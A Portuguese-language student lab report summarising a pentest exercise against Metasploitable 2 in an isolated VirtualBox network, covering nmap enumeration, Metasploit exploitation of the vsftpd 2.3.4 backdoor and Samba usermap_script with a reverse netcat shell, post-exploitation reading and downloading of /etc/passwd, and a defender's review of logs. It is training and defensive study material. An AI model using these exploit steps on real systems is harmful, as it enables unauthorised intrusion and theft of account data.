# Relatório de Estudo — Exercício 5: Relatório Consolidado do Lab Kali + Metasploitable 2

**Autor:** Pedro Nunes — estudante de cibersegurança (3º semestre), Bacabal-MA
**Data:** 14/12/2026
**Ambiente:** laboratório isolado próprio no VirtualBox, rede interna sem acesso à internet. Atacante: Kali Linux em 10.10.10.101. Alvo: Metasploitable 2 em 10.10.10.100 (Ubuntu 8.04, kernel 2.6.24-16-server). Nenhum sistema real foi atacado; exploração fora de laboratório só com autorização por escrito e escopo fechado.

## Objetivo

Fechar o ciclo dos Exercícios 1 a 4 num documento só, do jeito que um pentest de verdade é entregue: reconhecimento, duas vias de entrada, pós-exploração e a leitura dos rastros pela cadeira do defensor. Não é repetir os quatro relatórios — é amarrar a história completa e mostrar o método que ficou.

## Escopo e regras do laboratório

- Alvo único e conhecido: Metasploitable 2, máquina feita para ser vulnerável, em rede interna isolada, sem bridge para a rede de casa.
- Snapshot antes dos testes, para poder voltar atrás.
- Prova de impacto sem dano: baixar um arquivo como evidência, nada de alterar ou apagar o sistema.
- Cada exercício fechou com leitura defensiva: como o Blue Team detectaria aquilo.

## Fase 1 — Reconhecimento (Exercício 1)

```bash
nmap -sn 10.10.10.0/24
nmap -sS -sC -sV 10.10.10.100
```

O scan mapeou 23 portas abertas. Os achados que decidiram o resto do ciclo:

- **21/FTP — vsftpd 2.3.4**, com login anônimo permitido e texto puro. A versão denunciou a vulnerabilidade: essa é a versão com backdoor conhecida.
- **139/445 — Samba 3.0.20**, com acesso guest e `message_signing: disabled (dangerous, but default)`.
- Serviços antigos sem criptografia por toda parte: Telnet (23), rlogin/rsh (512–514), VNC (5900), MySQL 5.0.51a (3306), Tomcat 5.5 (8180), certificados vencidos desde 2010.

Lição da fase: **a versão do serviço é informação de ataque**. Quem enumera bem escolhe a porta certa antes de tentar qualquer exploração. E o `-sC` (scripts padrão do NSE) já faz perguntas que o `-sV` sozinho não faz: login anônimo, assinatura de mensagens, certificado vencido.

## Fase 2 — Primeira entrada: backdoor do vsftpd (Exercício 2)

```
search vsftpd 2.3.4
use exploit/unix/ftp/vsftpd_234_backdoor
show options
set RHOSTS 10.10.10.100
set LHOST 10.10.10.101
check
exploit
```

Resultado: "Backdoor has been spawned!", sessão Meterpreter como root (uid=0).

Erros que viraram aprendizado:
- RHOSTS configurado primeiro para o próprio Kali (.101): ConnectionRefused. **RHOSTS é o alvo, LHOST é o atacante.**
- `exploit` sem LHOST: erro de validação. A sessão reversa precisa saber para onde voltar.
- Payload inválido na versão do Metasploit: ler o erro e ajustar, em vez de repetir o comando.

## Fase 3 — Segunda entrada: Samba (Exercício 3)

```bash
searchsploit samba 3.0.20
```
```
use exploit/multi/samba/usermap_script
set RHOSTS 10.10.10.100
set LHOST 10.10.10.101
exploit
```

CVE-2007-2447, o "usermap script": shell `cmd/unix/reverse_netcat` como root. A primeira tentativa falhou sem criar sessão porque o LHOST estava em 10.0.2.15, a interface NAT do Kali, inalcançável pelo alvo. Corrigido para o IP da rede do lab, funcionou.

Lição da fase: **não depender de um caminho só**. Um alvo real pode ter a primeira porta fechada; quem enumerou bem já sabe qual é a segunda. E rede importa: o mesmo exploit falha ou funciona conforme a interface que você anuncia.

## Fase 4 — Pós-exploração (Exercício 4, parte Red)

Com a sessão aberta, o mapa por dentro:

```
shell
whoami / id / uname -a
cat /etc/passwd
ip a
ss -tuln
```

- Usuários da máquina revelados, incluindo contas humanas esquecidas (`service`, `user`) além do `msfadmin`.
- Portas escutando por dentro, incluindo a **6200**, a porta da backdoor disparada. Por dentro, a máquina conta mais do que o scan de fora.
- Prova de acesso sem dano: `download /etc/passwd` no Meterpreter (1,54 KiB). Erro de contexto no caminho: `download` não existe na shell do Linux, é comando do Meterpreter; `exit` volta sem perder a sessão.
- Gestão de sessões: `background`, `sessions`, `sessions -i 1`.

## Fase 5 — Os rastros (Exercício 4, parte Purple)

A virada de cadeira: login no alvo como administrador legítimo e caça ao que o ataque deixou.

| Onde procurei | O que apareceu |
|---|---|
| `/var/log/auth.log` | Só os registros do meu próprio `sudo`. A invasão **não aparece**: a backdoor não passa pelo login. |
| `/var/log/vsftpd.log` | Tudo: `CONNECT` do Kali com data e hora, e `OK LOGIN` anônimo com senha `IEUser@` — a assinatura do script ftp-anon do Nmap. |
| `/var/log/syslog` | O desenho da varredura: conexões rápidas do mesmo IP no Postfix e no Telnet. |
| `last` / `who` | `root pts/0` logado desde o início da sessão: a shell também registrou presença. |

Conclusão Purple: **o defensor que olha um log só está cego de um olho.** O registro de logins estava limpo; os logs de serviço tinham IP, horário e até a ferramenta usada. Defesa de verdade cruza os registros e alerta sobre padrões, não só sobre falha de senha.

## Linha do tempo do ciclo

- **12/12/2026** — Exercícios 1 a 3: reconhecimento, root via vsftpd, root via Samba. Relatórios de estudo e modelos para empresa publicados.
- **13/12/2026** — Guia de estudos a partir dos próprios prints, corrigindo RHOSTS × LHOST.
- **14/12/2026** — Lab Hydra no LabEx (força bruta em login, 4 erros depurados) e Exercício 4: pós-exploração, sessões e caça aos rastros, com modelo de empresa também na visão Purple, porque foi nele que a prática Purple aconteceu.
- **14/12/2026** — Exercício 5: este consolidado.

## O método que fica

1. **Enumerar antes de atacar**: host vivo, portas, serviços, versões. A versão escolhe o exploit.
2. **Configurar com consciência de rede**: alvo, atacante e interface certa; erro de rede parece erro de exploit.
3. **Ter segunda via**: dois caminhos de entrada provados valem mais que um truque decorado.
4. **Provar sem danificar**: evidência mínima e suficiente, como num pentest profissional.
5. **Sentar na cadeira do defensor**: caçar os próprios rastros ensina onde a defesa enxerga e onde ela é cega.
6. **Documentar tudo**: comandos, erros e correções. O erro registrado vira aprendizado; o erro escondido se repete.

## Limites honestos

Metasploitable 2 é um alvo de treino, feito para cair: sistemas reais têm atualizações, firewall, antivírus e gente olhando. O que este ciclo prova não é "consigo invadir qualquer empresa", e sim método: enumerar, explorar com autorização, provar impacto sem dano, ler os rastros e traduzir tudo em defesa. É esse método que se transfere para o trabalho com pequenos negócios.

---

*Prática em laboratório isolado. Exploração real só com autorização por escrito e escopo fechado.*
